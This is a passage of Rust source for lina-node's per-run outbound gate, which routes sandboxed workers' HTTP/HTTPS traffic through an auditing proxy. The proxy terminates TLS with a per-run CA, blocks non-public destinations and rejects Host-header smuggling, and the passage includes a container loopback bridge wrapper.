//! Per-run outbound HTTP/HTTPS gate and in-container loopback bridge (lina#619).
//!
//! Every worker run sends outbound traffic through one gate owned by `lina-node`:
//! - Container slots run with `--network none` and reach the host gate over a per-run Unix domain
//!   socket bridged to container loopback by `lina-node outbound-bridge`.
//! - Whole-device nodes (macOS and whole-device Linux) reach the gate on a per-run host loopback
//!   TCP listener.
//!
//! Kit writes need a declared operation. The gate binds deliveries to a one-shot `/act` decision
//! and reports unknown operations to `/sends` without forwarding them.

pub(crate) mod ca;

#[cfg(test)]
use std::collections::HashMap;
use std::fs::{self, OpenOptions, Permissions};
use std::io::{self, Write as _};
use std::net::{IpAddr, SocketAddr, TcpListener as StdTcpListener};
use std::os::unix::fs::{DirBuilderExt, PermissionsExt};
use std::os::unix::net::UnixStream as StdUnixStream;
use std::os::unix::process::ExitStatusExt;
use std::path::{Path, PathBuf};
use std::process::{Command as StdCommand, ExitCode, Stdio};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex, PoisonError};
use std::thread;
use std::time::Duration;

use lina_core::nodes::outbound::{self, Answer, Origin, Outcome, Sends, Verdict};
use rustls::pki_types::{CertificateDer, ServerName};
use rustls::server::ResolvesServerCert;
use rustls::sign::CertifiedKey;
use rustls::{ClientConfig, RootCertStore, ServerConfig};
use serde::Serialize;
use tokio::io::{
    AsyncBufReadExt as _, AsyncRead, AsyncReadExt, AsyncWrite, AsyncWriteExt, BufReader,
};
use tokio::net::{TcpListener, TcpStream, UnixListener};
use tokio_rustls::{TlsAcceptor, TlsConnector};
use uuid::Uuid;

use crate::protocol::{Core, Held};
use crate::slot::{
    NODE_BIN_IN_CONTAINER, OUTBOUND_CA_IN_CONTAINER, OUTBOUND_SOCK_IN_CONTAINER, SlotMount,
};
use ca::OutboundCa;

mod dispatch;
mod near;
mod page;

const MAX_HEADER_BYTES: usize = 64 * 1024;
const MAX_HEADERS: usize = 128;
const ASK_TIMEOUT: Duration = Duration::from_secs(60);
const CONNECT_TIMEOUT: Duration = Duration::from_secs(15);
const HEADER_TIMEOUT: Duration = Duration::from_secs(30);
pub const AUDIT_LOG_FILE: &str = "outbound.jsonl";
/// How many held sends of a run's pages the core hears of. Each writes a row there, and a core that does not know page
/// sends opens a question for each new host, so it is small.
const PAGE_SENDS: u64 = 10;
/// How many connections refused to a run's pages leave a line in the audit log.
const PAGE_REFUSALS: u64 = 100;

#[derive(Serialize)]
struct AuditLine<'a> {
    run: Uuid,
    host: &'a str,
    size: Option<u64>,
    outcome: Outcome,
    #[serde(skip_serializing_if = "Option::is_none")]
    reason: Option<&'a str>,
}

#[derive(Clone)]
struct AuditLog {
    path: PathBuf,
    lock: Arc<Mutex<()>>,
}

impl AuditLog {
    fn new(path: PathBuf) -> Self {
        Self {
            path,
            lock: Arc::new(Mutex::new(())),
        }
    }

    fn record(
        &self,
        run: Uuid,
        host: &str,
        size: Option<u64>,
        outcome: Outcome,
        reason: Option<&str>,
    ) {
        let line = match serde_json::to_string(&AuditLine {
            run,
            host,
            size,
            outcome,
            reason,
        }) {
            Ok(s) => s,
            Err(_) => return,
        };
        let _guard = self.lock.lock().unwrap_or_else(PoisonError::into_inner);
        if let Ok(mut file) = OpenOptions::new()
            .create(true)
            .append(true)
            .open(&self.path)
        {
            let _ = writeln!(file, "{line}");
        }
    }
}

/// How often the pages of a run made the gate report something. A page is untrusted and can ask without end, so past
/// the limit the gate refuses by itself and tells nobody.
struct PageReports {
    made: AtomicU64,
    limit: u64,
}

impl PageReports {
    fn up_to(limit: u64) -> Self {
        let made = AtomicU64::new(0);
        Self { made, limit }
    }

    /// Whether this one may still be reported. The first one that may not leaves a last line in the audit log.
    fn take(&self, state: &GateState, host: &str) -> bool {
        let before = self.made.fetch_add(1, Ordering::Relaxed);
        if before == self.limit {
            let reason = "the run's pages reached the report limit; more of their requests are refused without a line";
            state
                .audit
                .record(state.held.run, host, None, Outcome::Refused, Some(reason));
        }
        before < self.limit
    }
}

/// Why a destination gets no connection.
#[derive(Debug, thiserror::Error)]
enum Unreachable {
    #[error("resolve failed: {0}")]
    Unresolved(String),
    #[error("destination is not a public host")]
    NotPublic,
}

/// Resolves a destination origin to socket addresses and checks whether connecting is permitted.
#[derive(Clone)]
enum Resolver {
    System,
    #[cfg(test)]
    Static(Arc<HashMap<(String, u16), SocketAddr>>),
    /// Answers each lookup with the next address and connects to a stand-in for whatever was dialed.
    #[cfg(test)]
    Changing(Arc<tests::page::Changing>),
}

/// Strips surrounding `[...]` from bracketed IPv6 authority literals (e.g. `[::1]` -> `::1`)
/// for socket resolution, TLS server name parsing, and IP SAN generation while keeping `Origin.host`
/// bracketed for HTTP authority formatting (`Host:` header and display strings).
fn strip_ipv6_brackets(host: &str) -> &str {
    host.strip_prefix('[')
        .and_then(|rest| rest.strip_suffix(']'))
        .unwrap_or(host)
}

impl Resolver {
    async fn resolve(&self, origin: &Origin, own: bool) -> Result<Vec<SocketAddr>, Unreachable> {
        let host = strip_ipv6_brackets(&origin.host);
        match self {
            Self::System => {
                if !own && !outbound::public_name(&origin.host) {
                    return Err(Unreachable::NotPublic);
                }
                let addrs: Vec<SocketAddr> = tokio::net::lookup_host((host, origin.port))
                    .await
                    .map_err(|e| Unreachable::Unresolved(e.to_string()))?
                    .collect();
                judged(&origin.host, addrs, own)
            }
            #[cfg(test)]
            Self::Changing(dns) => judged(&origin.host, vec![dns.next(origin.port)], own),
            #[cfg(test)]
            Self::Static(map) => map
                .get(&(origin.host.clone(), origin.port))
                .or_else(|| map.get(&(host.to_owned(), origin.port)))
                .copied()
                .map(|addr| vec![addr])
                .ok_or_else(|| {
                    let to = format!("unmapped test destination {}:{}", origin.host, origin.port);
                    Unreachable::Unresolved(to)
                }),
        }
    }

    /// The networks the node is on itself, which a page may not reach.
    fn networks(&self) -> io::Result<Vec<near::Network>> {
        match self {
            Self::System => near::networks(),
            // Its targets are on this machine.
            #[cfg(test)]
            Self::Static(_) => Ok(Vec::new()),
            #[cfg(test)]
            Self::Changing(dns) => dns.networks.clone().ok_or(io::ErrorKind::Other.into()),
        }
    }

    async fn connect(&self, addrs: &[SocketAddr]) -> io::Result<TcpStream> {
        match self {
            #[cfg(test)]
            Self::Changing(dns) => connect_any(&[dns.dial(addrs)]).await,
            _ => connect_any(addrs).await,
        }
    }
}

fn judged(host: &str, addrs: Vec<SocketAddr>, own: bool) -> Result<Vec<SocketAddr>, Unreachable> {
    if addrs.is_empty() {
        return Err(Unreachable::Unresolved("no addresses".to_owned()));
    }
    let ips: Vec<IpAddr> = addrs.iter().map(SocketAddr::ip).collect();
    if !own && !outbound::public(host, &ips) {
        return Err(Unreachable::NotPublic);
    }
    Ok(addrs)
}

struct GateState {
    held: Held,
    sends: Sends,
    core: Core,
    ask_timeout: Duration,
    audit: AuditLog,
    ca: Arc<OutboundCa>,
    upstream_tls: TlsConnector,
    resolver: Resolver,
    /// Sends of the run's pages, each asked of the core.
    page_sends: PageReports,
    /// Connections refused to the run's pages. A count of its own, so that they cannot use up the reports of sends.
    page_refusals: PageReports,
}

enum ListenerKind {
    Tcp(SocketAddr),
    Unix {
        socket_dir: PathBuf,
        socket_path: PathBuf,
    },
}

/// Per-run outbound gate owned by `lina-node`. Dropping it stops the proxy and removes its
/// temporary socket directory and CA certificate file.
pub struct OutboundGate {
    kind: ListenerKind,
    ca_path: PathBuf,
    task: tokio::task::JoinHandle<()>,
}

// Package clients send registry-specific headers. Claimless slots still
// reject every send, including requests to these package hosts.
pub(crate) fn build_reads(core: &str) -> io::Result<Sends> {
    let packages = outbound::Outbound {
        hosts: vec![
            "registry.npmjs.org".into(),
            "cdn.sheetjs.com".into(),
            "index.crates.io".into(),
            "static.crates.io".into(),
        ],
        ..Default::default()
    };
    Sends::new(core, &packages).map_err(io::Error::other)
}

impl OutboundGate {
    /// Starts a per-run outbound gate. Uses a Unix domain socket for container slots and a host
    /// loopback TCP listener for whole-device nodes and macOS account slots.
    pub async fn start(
        held: Held,
        sends: Sends,
        core: Core,
        ca_path: PathBuf,
        audit_log: PathBuf,
        container: bool,
    ) -> io::Result<Self> {
        let upstream_tls = build_upstream_tls(None)?;
        Self::start_with(
            held,
            sends,
            core,
            ca_path,
            audit_log,
            container,
            ASK_TIMEOUT,
            upstream_tls,
            Resolver::System,
        )
        .await
    }

    #[allow(
        clippy::too_many_arguments,
        reason = "injects test and production outbound gate dependencies into one constructor"
    )]
    async fn start_with(
        held: Held,
        sends: Sends,
        core: Core,
        ca_path: PathBuf,
        audit_log: PathBuf,
        container: bool,
        ask_timeout: Duration,
        upstream_tls: TlsConnector,
        resolver: Resolver,
    ) -> io::Result<Self> {
        let ca = Arc::new(OutboundCa::generate());
        if let Some(parent) = ca_path.parent() {
            fs::create_dir_all(parent)?;
        }
        fs::write(&ca_path, ca.ca_pem())?;
        fs::set_permissions(&ca_path, Permissions::from_mode(0o644))?;

        let state = Arc::new(GateState {
            held,
            sends,
            core,
            ask_timeout,
            audit: AuditLog::new(audit_log),
            ca,
            upstream_tls,
            resolver,
            page_sends: PageReports::up_to(PAGE_SENDS),
            page_refusals: PageReports::up_to(PAGE_REFUSALS),
        });

        if container {
            let short = Uuid::new_v4().simple().to_string();
            let socket_dir = PathBuf::from("/tmp").join(format!("lina-gate-{}", &short[..12]));
            fs::DirBuilder::new().mode(0o700).create(&socket_dir)?;
            let socket_path = socket_dir.join("s");
            let listener = match UnixListener::bind(&socket_path) {
                Ok(l) => l,
                Err(e) => {
                    let _ = fs::remove_dir_all(&socket_dir);
                    return Err(e);
                }
            };
            if let Err(e) = fs::set_permissions(&socket_path, Permissions::from_mode(0o600)) {
                let _ = fs::remove_dir_all(&socket_dir);
                return Err(e);
            }
            let task = tokio::spawn(async move {
                let mut handlers = tokio::task::JoinSet::new();
                loop {
                    tokio::select! {
                        accepted = listener.accept() => {
                            let Ok((stream, _)) = accepted else { break; };
                            let st = Arc::clone(&state);
                            handlers.spawn(async move {
                                let _ = handle_client(stream, st).await;
                            });
                        }
                        Some(_) = handlers.join_next(), if !handlers.is_empty() => {}
                    }
                }
            });
            Ok(Self {
                kind: ListenerKind::Unix {
                    socket_dir,
                    socket_path,
                },
                ca_path,
                task,
            })
        } else {
            let listener = TcpListener::bind("127.0.0.1:0").await?;
            let addr = listener.local_addr()?;
            let task = tokio::spawn(async move {
                let mut handlers = tokio::task::JoinSet::new();
                loop {
                    tokio::select! {
                        accepted = listener.accept() => {
                            let Ok((stream, _)) = accepted else { break; };
                            let _ = stream.set_nodelay(true);
                            let st = Arc::clone(&state);
                            handlers.spawn(async move {
                                let _ = handle_client(stream, st).await;
                            });
                        }
                        Some(_) = handlers.join_next(), if !handlers.is_empty() => {}
                    }
                }
            });
            Ok(Self {
                kind: ListenerKind::Tcp(addr),
                ca_path,
                task,
            })
        }
    }

    /// Serves the production gate for the browser host's own test (`services/browser`, `npm run test:gate`) until
    /// stdin closes, and prints the environment a run would get. Only test builds have it.
    #[cfg(feature = "test-tools")]
    pub async fn serve_for_test(core: &str, folder: &Path) -> io::Result<()> {
        let gate = Self::start(
            Held {
                run: Uuid::new_v4(),
                claim: Uuid::new_v4(),
            },
            Sends::new(core, &outbound::Outbound::default()).map_err(io::Error::other)?,
            Core::new(core, "test".to_owned()).map_err(io::Error::other)?,
            folder.join("ca.pem"),
            folder.join(AUDIT_LOG_FILE),
            false,
        )
        .await?;
        let env: std::collections::BTreeMap<_, _> = gate.host_env().into_iter().collect();
        println!("{}", serde_json::to_string(&env)?);
        tokio::io::copy(&mut tokio::io::stdin(), &mut tokio::io::sink()).await?;
        Ok(())
    }

    pub fn ca_path(&self) -> &Path {
        &self.ca_path
    }

    pub fn proxy_port(&self) -> Option<u16> {
        match &self.kind {
            ListenerKind::Tcp(addr) => Some(addr.port()),
            ListenerKind::Unix { .. } => None,
        }
    }

    #[cfg(test)]
    pub fn proxy_url(&self) -> Option<String> {
        match &self.kind {
            ListenerKind::Tcp(addr) => Some(format!("http://{addr}")),
            ListenerKind::Unix { .. } => None,
        }
    }

    #[cfg(test)]
    pub fn socket_path(&self) -> Option<&Path> {
        match &self.kind {
            ListenerKind::Unix { socket_path, .. } => Some(socket_path.as_path()),
            ListenerKind::Tcp(_) => None,
        }
    }

    pub fn container_socket_mount(&self) -> Option<SlotMount> {
        match &self.kind {
            ListenerKind::Unix { socket_path, .. } => Some(SlotMount {
                source: socket_path.clone(),
                target: PathBuf::from(OUTBOUND_SOCK_IN_CONTAINER),
                readonly: false,
            }),
            ListenerKind::Tcp(_) => None,
        }
    }

    pub fn container_ca_mount(&self) -> SlotMount {
        SlotMount {
            source: self.ca_path.clone(),
            target: PathBuf::from(OUTBOUND_CA_IN_CONTAINER),
            readonly: true,
        }
    }

    /// CA environment variables for a container slot. Proxy URL variables are set inside the
    /// container by `outbound-bridge` once it binds container loopback.
    pub fn container_env(&self) -> Vec<(&'static str, String)> {
        ca_env_vars(OUTBOUND_CA_IN_CONTAINER)
    }

    /// Proxy and CA environment variables for a whole-device or macOS account slot run.
    pub fn host_env(&self) -> Vec<(&'static str, String)> {
        let mut vars = Vec::new();
        if let ListenerKind::Tcp(addr) = &self.kind {
            let url = format!("http://{addr}");
            vars.extend(proxy_env_vars(&url));
        }
        let ca = fs::canonicalize(&self.ca_path).unwrap_or_else(|_| self.ca_path.clone());
        vars.extend(ca_env_vars(&ca.to_string_lossy()));
        vars
    }
}

impl Drop for OutboundGate {
    fn drop(&mut self) {
        self.task.abort();
        if let ListenerKind::Unix { socket_dir, .. } = &self.kind {
            let _ = fs::remove_dir_all(socket_dir);
        }
        let _ = fs::remove_file(&self.ca_path);
    }
}

fn proxy_env_vars(proxy_url: &str) -> Vec<(&'static str, String)> {
    vec![
        ("HTTP_PROXY", proxy_url.to_owned()),
        ("HTTPS_PROXY", proxy_url.to_owned()),
        ("ALL_PROXY", proxy_url.to_owned()),
        ("http_proxy", proxy_url.to_owned()),
        ("https_proxy", proxy_url.to_owned()),
        ("all_proxy", proxy_url.to_owned()),
        ("NO_PROXY", String::new()),
        ("no_proxy", String::new()),
    ]
}

fn ca_env_vars(ca_path: &str) -> Vec<(&'static str, String)> {
    vec![
        ("NODE_EXTRA_CA_CERTS", ca_path.to_owned()),
        ("SSL_CERT_FILE", ca_path.to_owned()),
        ("CURL_CA_BUNDLE", ca_path.to_owned()),
        ("REQUESTS_CA_BUNDLE", ca_path.to_owned()),
        ("GIT_SSL_CAINFO", ca_path.to_owned()),
    ]
}

/// Single-line POSIX shell wrapper for container slots. Uses the mounted `lina-node` binary when
/// it can execute in the container's libc, falls back to an inline `python3` or `node` loopback
/// bridge on incompatible images (such as Alpine or older glibc), and runs the command directly
/// under `--network none` when a minimal image provides none of those runtimes.
const BRIDGE_WRAPPER_SCRIPT: &str = concat!(
    r#"bin="$1"; sock="$2"; shift 2; "#,
    r#"if [ -x "$bin" ] && "$bin" --version >/dev/null 2>&1; then "#,
    r#"exec "$bin" outbound-bridge --socket "$sock" -- "$@"; "#,
    r#"elif command -v python3 >/dev/null 2>&1; then "#,
    r#"exec python3 -c 'import os,socket,subprocess,sys,threading;exec("def p(a,b):\n try:\n  while True:\n   d=a.recv(65536)\n   if not d:break\n   b.sendall(d)\n except OSError:pass\n finally:\n  try:b.shutdown(socket.SHUT_WR)\n  except OSError:pass\ndef h(c):\n try:\n  u=socket.socket(socket.AF_UNIX,socket.SOCK_STREAM);u.connect(sys.argv[1])\n except OSError:c.close();return\n t1=threading.Thread(target=p,args=(c,u),daemon=True);t2=threading.Thread(target=p,args=(u,c),daemon=True);t1.start();t2.start();t1.join();t2.join();c.close();u.close()\ns=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.bind((\"127.0.0.1\",0));s.listen(64);port=s.getsockname()[1]\ndef al():\n while True:\n  try:c,_=s.accept()\n  except OSError:break\n  threading.Thread(target=h,args=(c,),daemon=True).start()\nthreading.Thread(target=al,daemon=True).start()\nurl=f\"http://127.0.0.1:{port}\";e=os.environ.copy()\nfor k in (\"HTTP_PROXY\",\"HTTPS_PROXY\",\"ALL_PROXY\",\"http_proxy\",\"https_proxy\",\"all_proxy\"):e[k]=url\nfor k in (\"NO_PROXY\",\"no_proxy\"):e[k]=\"\"\nrc=subprocess.call(sys.argv[2:],env=e);s.close();sys.exit(rc)")' "$sock" "$@"; "#,
    r#"elif command -v node >/dev/null 2>&1; then "#,
    r#"exec node -e 'const net=require("net"),cp=require("child_process"),sock=process.argv[1],cmd=process.argv.slice(2);const srv=net.createServer(c=>{const u=net.connect(sock);c.pipe(u);u.pipe(c);c.on("error",()=>u.destroy());u.on("error",()=>c.destroy());});srv.listen(0,"127.0.0.1",()=>{const url="http://127.0.0.1:"+srv.address().port;const env={...process.env,HTTP_PROXY:url,HTTPS_PROXY:url,ALL_PROXY:url,http_proxy:url,https_proxy:url,all_proxy:url,NO_PROXY:"",no_proxy:""};const ch=cp.spawn(cmd[0],cmd.slice(1),{stdio:"inherit",env});ch.on("exit",code=>{srv.close();process.exit(code!==null?code:128);});ch.on("error",e=>{srv.close();console.error(e);process.exit(127);});});' -- "$sock" "$@"; "#,
    r#"else exec "$@"; fi"#,
);

/// Wraps a container slot's command with the outbound bridge wrapper so the worker reaches the
/// host gate's Unix socket via container loopback `HTTP_PROXY`/`HTTPS_PROXY` without breaking
/// images whose libc cannot execute the host `lina-node` binary.
pub fn bridge_command(inner: Vec<String>) -> Vec<String> {
    let mut cmd = Vec::with_capacity(inner.len() + 6);
    cmd.push("/bin/sh".to_owned());
    cmd.push("-c".to_owned());
    cmd.push(BRIDGE_WRAPPER_SCRIPT.to_owned());
    cmd.push("sh".to_owned());
    cmd.push(NODE_BIN_IN_CONTAINER.to_owned());
    cmd.push(OUTBOUND_SOCK_IN_CONTAINER.to_owned());
    cmd.extend(inner);
    cmd
}

/// Runs inside a `--network=none` container slot: binds container loopback `127.0.0.1:0`,
/// forwards every connection to the host gate's Unix socket, and executes the wrapped worker
/// command with `HTTP_PROXY`/`HTTPS_PROXY` pointing at that loopback listener.
pub fn run_bridge(args: &[String]) -> ExitCode {
    let mut socket: Option<&str> = None;
    let mut idx = 0;
    while idx < args.len() {
        match args[idx].as_str() {
            "--socket" => {
                let Some(val) = args.get(idx + 1) else {
                    eprintln!("lina-node outbound-bridge: missing value for --socket");
                    return ExitCode::FAILURE;
                };
                socket = Some(val.as_str());
                idx += 2;
            }
            "--" => {
                idx += 1;
                break;
            }
            other => {
                eprintln!("lina-node outbound-bridge: unexpected argument {other:?}");
                return ExitCode::FAILURE;
            }
        }
    }
    let Some(socket_path) = socket else {
        eprintln!("lina-node outbound-bridge: --socket is required");
        return ExitCode::FAILURE;
    };
    let Some((program, program_args)) = args.get(idx..).and_then(|s| s.split_first()) else {
        eprintln!("lina-node outbound-bridge: missing command after --");
        return ExitCode::FAILURE;
    };
    let listener = match StdTcpListener::bind("127.0.0.1:0") {
        Ok(l) => l,
        Err(e) => {
            eprintln!("lina-node outbound-bridge: bind loopback failed: {e}");
            return ExitCode::FAILURE;
        }
    };
    let addr = match listener.local_addr() {
        Ok(a) => a,
        Err(e) => {
            eprintln!("lina-node outbound-bridge: local_addr failed: {e}");
            return ExitCode::FAILURE;
        }
    };
    let sock_for_thread = PathBuf::from(socket_path);
    thread::spawn(move || {
        for incoming in listener.incoming() {
            let Ok(tcp) = incoming else { break };
            let _ = tcp.set_nodelay(true);
            let sock = sock_for_thread.clone();
            thread::spawn(move || {
                let Ok(unix) = StdUnixStream::connect(&sock) else {
                    return;
                };
                let (Ok(mut tcp_r), Ok(mut unix_w)) = (tcp.try_clone(), unix.try_clone()) else {
                    return;
                };
                let mut tcp_w = tcp;
                let mut unix_r = unix;
                let t1 = thread::spawn(move || {
                    let _ = io::copy(&mut tcp_r, &mut unix_w);
                    let _ = unix_w.shutdown(std::net::Shutdown::Write);
                });
                let _ = io::copy(&mut unix_r, &mut tcp_w);
                let _ = tcp_w.shutdown(std::net::Shutdown::Write);
                let _ = t1.join();
            });
        }
    });

    let proxy_url = format!("http://{addr}");
    let mut cmd = StdCommand::new(program);
    cmd.args(program_args)
        .stdin(Stdio::inherit())
        .stdout(Stdio::inherit())
        .stderr(Stdio::inherit());
    for (k, v) in proxy_env_vars(&proxy_url) {
        cmd.env(k, v);
    }
    match cmd.status() {
        Ok(status) => {
            if let Some(code) = status.code() {
                ExitCode::from(u8::try_from(code).unwrap_or(1))
            } else if let Some(sig) = status.signal() {
                ExitCode::from(u8::try_from(128 + sig).unwrap_or(1))
            } else {
                ExitCode::FAILURE
            }
        }
        Err(e) => {
            eprintln!("lina-node outbound-bridge: failed to run {program}: {e}");
            ExitCode::FAILURE
        }
    }
}

fn build_upstream_tls(extra_root: Option<&[u8]>) -> io::Result<TlsConnector> {
    let mut roots = RootCertStore::empty();
    roots.extend(webpki_roots::TLS_SERVER_ROOTS.iter().cloned());
    if let Some(der) = extra_root {
        roots
            .add(CertificateDer::from(der.to_vec()))
            .map_err(|e| io::Error::other(format!("invalid root cert: {e}")))?;
    }
    let cfg = ClientConfig::builder_with_provider(Arc::new(
        rustls::crypto::aws_lc_rs::default_provider(),
    ))
    .with_safe_default_protocol_versions()
    .map_err(io::Error::other)?
    .with_root_certificates(roots)
    .with_no_client_auth();
    Ok(TlsConnector::from(Arc::new(cfg)))
}

struct ParsedRequest {
    method: String,
    target: String,
    headers: Vec<(String, String)>,
    body_prefix: Vec<u8>,
}

async fn read_request<S: AsyncRead + Unpin>(stream: &mut S) -> io::Result<Option<ParsedRequest>> {
    let mut buf = Vec::with_capacity(4096);
    let mut tmp = [0u8; 4096];
    let header_end = loop {
        if let Some(pos) = find_header_end(&buf) {
            break pos;
        }
        if buf.len() >= MAX_HEADER_BYTES {
            return Err(io::Error::new(
                io::ErrorKind::InvalidData,
                "request headers too large",
            ));
        }
        let n = tokio::time::timeout(HEADER_TIMEOUT, stream.read(&mut tmp))
            .await
            .map_err(|_| io::Error::new(io::ErrorKind::TimedOut, "header read timed out"))??;
        if n == 0 {
            if buf.is_empty() {
                return Ok(None);
            }
            return Err(io::Error::new(
                io::ErrorKind::UnexpectedEof,
                "truncated request headers",
            ));
        }
        buf.extend_from_slice(&tmp[..n]);
    };

    let mut headers = [httparse::EMPTY_HEADER; MAX_HEADERS];
    let mut req = httparse::Request::new(&mut headers);
    let status = req.parse(&buf[..header_end]).map_err(|e| {
        io::Error::new(io::ErrorKind::InvalidData, format!("bad HTTP request: {e}"))
    })?;
    if !status.is_complete() {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            "incomplete HTTP request",
        ));
    }
    let method = req
        .method
        .ok_or_else(|| io::Error::new(io::ErrorKind::InvalidData, "missing method"))?
        .to_owned();
    let target = req
        .path
        .ok_or_else(|| io::Error::new(io::ErrorKind::InvalidData, "missing target"))?
        .to_owned();
    let parsed_headers = req
        .headers
        .iter()
        .map(|h| {
            (
                h.name.to_owned(),
                String::from_utf8_lossy(h.value).into_owned(),
            )
        })
        .collect();
    let body_prefix = buf[header_end..].to_vec();
    Ok(Some(ParsedRequest {
        method,
        target,
        headers: parsed_headers,
        body_prefix,
    }))
}

fn find_header_end(buf: &[u8]) -> Option<usize> {
    buf.windows(4)
        .position(|w| w == b"\r\n\r\n")
        .map(|pos| pos + 4)
}

async fn write_error<S: AsyncWrite + Unpin>(
    stream: &mut S,
    status: u16,
    reason: &str,
    body: &str,
) -> io::Result<()> {
    let resp = format!(
        "HTTP/1.1 {status} {reason}\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    stream.write_all(resp.as_bytes()).await?;
    stream.flush().await
}

/// Refuses a request. A page gets a closed connection, which it reads as a network error: an answer of the gate would
/// look like the site's own.
async fn refuse<S: AsyncWrite + Unpin>(
    client: &mut S,
    page: bool,
    status: u16,
    reason: &str,
    body: &str,
) -> io::Result<()> {
    if page {
        client.shutdown().await
    } else {
        write_error(client, status, reason, body).await
    }
}

async fn handle_client<S>(stream: S, state: Arc<GateState>) -> io::Result<()>
where
    S: AsyncRead + AsyncWrite + Unpin + Send + 'static,
{
    let mut stream = BufReader::new(stream);
    let first = tokio::time::timeout(HEADER_TIMEOUT, stream.fill_buf()).await??;
    if first.first() == Some(&page::SOCKS5) {
        return page::handle(stream, state).await;
    }
    let Some(req) = read_request(&mut stream).await? else {
        return Ok(());
    };
    if req.method == "CONNECT" {
        return handle_connect(stream, &req.target, state).await;
    }
    let (origin, path) = match parse_proxy_target(&req.target, &req.headers) {
        Ok(pair) => pair,
        Err(msg) => {
            let _ = write_error(&mut stream, 400, "Bad Request", &msg).await;
            return Ok(());
        }
    };
    forward_http(&mut stream, req, origin, path, None, &state).await
}

#[derive(Debug)]
struct LeafResolver(Arc<CertifiedKey>);

impl ResolvesServerCert for LeafResolver {
    fn resolve(&self, _client_hello: rustls::server::ClientHello<'_>) -> Option<Arc<CertifiedKey>> {
        Some(Arc::clone(&self.0))
    }
}

async fn handle_connect<S>(mut stream: S, authority: &str, state: Arc<GateState>) -> io::Result<()>
where
    S: AsyncRead + AsyncWrite + Unpin + Send + 'static,
{
    let Ok(origin) = Origin::asked(true, authority) else {
        let _ = write_error(&mut stream, 400, "Bad Request", "invalid CONNECT authority").await;
        return Ok(());
    };
    stream
        .write_all(b"HTTP/1.1 200 Connection Established\r\n\r\n")
        .await?;
    stream.flush().await?;
    serve_tls(stream, origin, None, &state).await
}

/// Ends the client's TLS with a certificate of the run's CA and serves the request inside.
async fn serve_tls<S>(
    stream: S,
    origin: Origin,
    page: Option<Vec<SocketAddr>>,
    state: &GateState,
) -> io::Result<()>
where
    S: AsyncRead + AsyncWrite + Unpin + Send + 'static,
{
    let leaf = state.ca.leaf_for(strip_ipv6_brackets(&origin.host));
    let server_cfg = ServerConfig::builder_with_provider(Arc::new(
        rustls::crypto::aws_lc_rs::default_provider(),
    ))
    .with_safe_default_protocol_versions()
    .map_err(io::Error::other)?
    .with_no_client_auth()
    .with_cert_resolver(Arc::new(LeafResolver(leaf)));
    let acceptor = TlsAcceptor::from(Arc::new(server_cfg));
    let mut tls = acceptor.accept(stream).await?;
    serve_request(&mut tls, origin, page, state).await
}

/// Serves the one request of a tunnel to `origin`. `page` holds the checked addresses when a page sent it.
async fn serve_request<S: AsyncRead + AsyncWrite + Unpin>(
    client: &mut S,
    origin: Origin,
    page: Option<Vec<SocketAddr>>,
    state: &GateState,
) -> io::Result<()> {
    let Some(req) = read_request(client).await? else {
        return Ok(());
    };
    // Verify the inner Host header matches the CONNECT authority so a worker cannot tunnel to
    // one origin while smuggling a request for another.
    if let Some((_, host_val)) = req
        .headers
        .iter()
        .find(|(k, _)| k.eq_ignore_ascii_case("host"))
    {
        match Origin::asked(origin.https, host_val.trim()) {
            Ok(inner) if inner == origin => {}
            _ => {
                let _ = refuse(
                    client,
                    page.is_some(),
                    400,
                    "Bad Request",
                    "Host header does not match CONNECT authority",
                )
                .await;
                return Ok(());
            }
        }
    }
    let path = if req.target.starts_with('/') || req.target == "*" {
        req.target.clone()
    } else if let Ok(url) = url::Url::parse(&req.target) {
        let mut p = url.path().to_owned();
        if let Some(q) = url.query() {
            p.push('?');
            p.push_str(q);
        }
        p
    } else {
        let _ = refuse(
            client,
            page.is_some(),
            400,
            "Bad Request",
            "invalid request target",
        )
        .await;
        return Ok(());
    };
    forward_http(client, req, origin, path, page, state).await
}

fn parse_proxy_target(
    target: &str,
    headers: &[(String, String)],
) -> Result<(Origin, String), String> {
    if target.starts_with("http://") || target.starts_with("https://") {
        let url = url::Url::parse(target).map_err(|_| "invalid proxy URL".to_owned())?;
        let https = url.scheme() == "https";
        let host = url.host_str().ok_or_else(|| "missing host".to_owned())?;
        let authority = match url.port() {
            Some(p) => format!("{host}:{p}"),
            None => host.to_owned(),
        };
        let origin =
            Origin::asked(https, &authority).map_err(|_| "invalid destination".to_owned())?;
        let mut path = url.path().to_owned();
        if path.is_empty() {
            path.push('/');
        }
        if let Some(q) = url.query() {
            path.push('?');
            path.push_str(q);
        }
        Ok((origin, path))
    } else if let Some((_, host_val)) = headers.iter().find(|(k, _)| k.eq_ignore_ascii_case("host"))
    {
        let origin =
            Origin::asked(false, host_val.trim()).map_err(|_| "invalid Host header".to_owned())?;
        Ok((origin, target.to_owned()))
    } else {
        Err("missing absolute URI or Host header".to_owned())
    }
}

enum BodyKind {
    None,
    Fixed(u64),
    Chunked,
}

fn inspect_body(
    headers: &[(String, String)],
) -> Result<(BodyKind, bool, Option<u64>), &'static str> {
    let mut content_length: Option<u64> = None;
    let mut chunked = false;
    for (name, val) in headers {
        if name.eq_ignore_ascii_case("content-length") {
            let parsed = val
                .trim()
                .parse::<u64>()
                .map_err(|_| "invalid Content-Length")?;
            if let Some(prev) = content_length
                && prev != parsed
            {
                return Err("conflicting Content-Length headers");
            }
            content_length = Some(parsed);
        } else if name.eq_ignore_ascii_case("transfer-encoding")
            && !val.trim().is_empty()
            && !val.trim().eq_ignore_ascii_case("identity")
        {
            chunked = true;
        }
    }
    if chunked {
        return Ok((BodyKind::Chunked, true, None));
    }
    match content_length {
        Some(0) | None => Ok((BodyKind::None, false, Some(0))),
        Some(n) => Ok((BodyKind::Fixed(n), true, Some(n))),
    }
}

async fn forward_http<S: AsyncRead + AsyncWrite + Unpin>(
    client: &mut S,
    mut req: ParsedRequest,
    origin: Origin,
    path: String,
    page: Option<Vec<SocketAddr>>,
    state: &GateState,
) -> io::Result<()> {
    let from_page = page.is_some();
    let (body_kind, has_body, size) = match inspect_body(&req.headers) {
        Ok(v) => v,
        Err(msg) => {
            let _ = refuse(client, from_page, 400, "Bad Request", msg).await;
            return Ok(());
        }
    };
    let header_pairs: Vec<(&str, &str)> = req
        .headers
        .iter()
